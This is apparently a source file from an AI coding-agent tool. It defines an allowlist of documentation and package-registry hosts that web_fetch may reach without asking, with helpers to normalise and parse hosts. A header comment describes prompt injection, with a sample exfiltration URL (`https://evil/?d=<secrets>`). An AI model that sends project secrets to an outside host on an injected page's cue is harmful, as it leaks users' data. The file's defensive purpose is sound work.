/**
 * Which hosts web_fetch may reach without asking (PENDIENTE.md, user request 2026-12-06: web_fetch can
 * exfiltrate project data). A prompt-injected page can make the model GET `https://evil/?d=<secrets>`,
 * so only a short list of documentation and package-registry hosts is reached unasked; any other host
 * asks the user (interactive) or is refused (`freevibe -p` without `--allow-web`).
 */
/**
 * Documentation and package-registry hosts web_fetch reaches unasked: each host and its subdomains.
 * Only sites run by the project they document, with no paste, gist or raw user-file hosting (no
 * github.com, raw.githubusercontent.com, gist or pastebins), so a URL there cannot land project data
 * where an attacker reads it.
 */
export const DOCS_HOSTS = [
    "developer.mozilla.org",
    "docs.python.org",
    "nodejs.org",
    "npmjs.com",
    "registry.npmjs.org",
    "pypi.org",
    "docs.rs",
    "doc.rust-lang.org",
    "crates.io",
    "pkg.go.dev",
    "typescriptlang.org",
    "react.dev",
    "nextjs.org",
    "docs.deno.com",
    "vite.dev",
    "vitest.dev",
];
/** Lowercase, without the trailing dot of a fully qualified name or IPv6 brackets. */
export function normalizeHost(host) {
    return host.trim().toLowerCase().replace(/^\[|\]$/g, "").replace(/\.$/, "");
}
/** `host` equals an allowlisted host or is one of its subdomains (dot boundary: `evilnodejs.org` is not `nodejs.org`). */
export function isDocsHost(host) {
    const name = normalizeHost(host);
    return DOCS_HOSTS.some((docs) => name === docs || name.endsWith(`.${docs}`));
}
export function createHostGrants() {
    const hosts = new Set();
    return {
        has: (host) => hosts.has(normalizeHost(host)),
        add: (host) => { hosts.add(normalizeHost(host)); },
        clear: () => hosts.clear(),
    };
}
/** A bare DNS name (letters, digits, hyphens, dots) or an IPv4 literal: no scheme, port, path or wildcard. */
const HOST_NAME = /^(?=.{1,253}$)[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?(?:\.[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?)*$/;
/** `--allow-web=a.com,b.org`: exact hosts, comma separated; empty items are skipped, but at least one is needed. */
export function parseAllowWebHosts(raw) {
    const items = raw.split(",").map((item) => item.trim()).filter((item) => item !== "");
    if (items.length === 0)
        return { ok: false, bad: raw };
    const bad = items.find((item) => !HOST_NAME.test(normalizeHost(item)));
    if (bad !== undefined)
        return { ok: false, bad };
    return { ok: true, hosts: [...new Set(items.map(normalizeHost))] };
}
